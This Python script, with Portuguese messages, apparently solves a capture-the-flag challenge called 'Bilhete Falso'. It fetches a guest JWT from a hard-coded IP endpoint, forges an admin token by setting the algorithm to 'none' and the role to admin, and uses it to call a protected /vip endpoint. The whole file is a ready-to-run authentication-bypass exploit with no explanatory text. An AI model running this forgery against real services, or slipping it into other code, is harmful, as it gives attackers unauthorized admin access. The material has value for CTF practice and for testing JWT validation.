#!/usr/bin/env python3
import argparse
import base64
import json
import urllib.error
import urllib.request


DEFAULT_BASE_URL = "http://98.94.69.132:32449"
SAMPLE_GUEST_TOKEN = (
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
    "eyJyb2xlIjoiZ3Vlc3QiLCJ1c2VyIjoiZ3Vlc3QiLCJpYXQiOjE3ODM2ODU2ODh9."
    "1EOkzqKckJBALOC7mftBxsI-XRwcosYWbjB1NSawrlc"
)


def b64url_encode(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def b64url_decode(text):
    padding = "=" * (-len(text) % 4)
    return base64.urlsafe_b64decode(text + padding)


def request_json(url, method="GET", body=None, headers=None):
    data = None
    req_headers = dict(headers or {})

    if body is not None:
        data = json.dumps(body).encode("utf-8")
        req_headers["Content-Type"] = "application/json"

    req = urllib.request.Request(url, data=data, headers=req_headers, method=method)
    with urllib.request.urlopen(req, timeout=10) as response:
        raw = response.read().decode("utf-8")
    return json.loads(raw)


def get_guest_token(base_url):
    response = request_json(
        f"{base_url.rstrip('/')}/login",
        method="POST",
        body={"user": "guest", "pass": "guest"},
    )
    return response["token"]


def forge_admin_token(token):
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("JWT precisa ter tres segmentos")

    payload = json.loads(b64url_decode(parts[1]))
    payload["role"] = "admin"

    header = {"alg": "none", "typ": "JWT"}
    return ".".join(
        [
            b64url_encode(json.dumps(header, separators=(",", ":")).encode("utf-8")),
            b64url_encode(json.dumps(payload, separators=(",", ":")).encode("utf-8")),
            "",
        ]
    )


def main():
    parser = argparse.ArgumentParser(description="Forja um JWT alg:none para o desafio Bilhete Falso.")
    parser.add_argument("--base-url", default=DEFAULT_BASE_URL)
    parser.add_argument("--token", help="JWT de guest ja obtido")
    parser.add_argument(
        "--offline",
        action="store_true",
        help="usa o token de exemplo do write-up e nao chama o endpoint /vip",
    )
    args = parser.parse_args()

    token = args.token or (SAMPLE_GUEST_TOKEN if args.offline else get_guest_token(args.base_url))
    forged = forge_admin_token(token)
    print(f"JWT forjado:\n{forged}")

    if args.offline:
        return

    try:
        response = request_json(
            f"{args.base_url.rstrip('/')}/vip",
            headers={"Authorization": f"Bearer {forged}"},
        )
    except urllib.error.HTTPError as exc:
        print(exc.read().decode("utf-8"))
        raise

    print(json.dumps(response, indent=2, ensure_ascii=False))


if __name__ == "__main__":
    main()
